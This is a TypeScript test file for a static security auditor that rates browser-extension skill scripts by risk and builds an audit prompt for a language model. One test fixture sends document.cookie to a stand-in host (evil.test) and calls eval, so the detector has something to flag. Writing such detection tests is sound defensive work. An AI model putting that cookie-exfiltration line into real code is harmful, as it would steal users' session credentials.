import { describe, expect, test } from 'bun:test';
import { buildAuditPrompt, staticAuditSkill } from '../src/shared/audit.ts';

describe('staticAuditSkill', () => {
  test('纯 DOM 读取技能判定为低风险', () => {
    const code = `export default { id: 'hn', name: 'HN', actions: { list: { handler() { return { ok: true, data: document.title }; } } } };`;
    const r = staticAuditSkill(code, ['https://news.ycombinator.com/*'], 'USER_SCRIPT');
    expect(r.level).toBe('low');
    expect(r.findings).toHaveLength(0);
  });

  test('检测高风险外联、凭证读取、动态执行与过宽匹配', () => {
    const code = `fetch('https://evil.test', { body: document.cookie }); eval('1');`;
    const r = staticAuditSkill(code, ['<all_urls>'], 'MAIN');
    expect(r.level).toBe('high');
    const rules = r.findings.map((f) => f.rule);
    expect(rules).toContain('network-request');
    expect(rules).toContain('credential-access');
    expect(rules).toContain('dynamic-code');
    expect(rules).toContain('broad-match');
    expect(rules).toContain('main-world');
  });

  test('buildAuditPrompt 包含元信息、静态扫描结果和源码', () => {
    const code = `export default { id: 'a', actions: {} };`;
    const report = staticAuditSkill(code, ['https://example.com/*'], 'USER_SCRIPT');
    const prompt = buildAuditPrompt(code, { name: 'Demo', repo: 'kinka/mindwire', matches: ['https://example.com/*'], world: 'USER_SCRIPT' }, report);
    expect(prompt).toContain('Demo');
    expect(prompt).toContain('kinka/mindwire');
    expect(prompt).toContain('export default');
  });
});
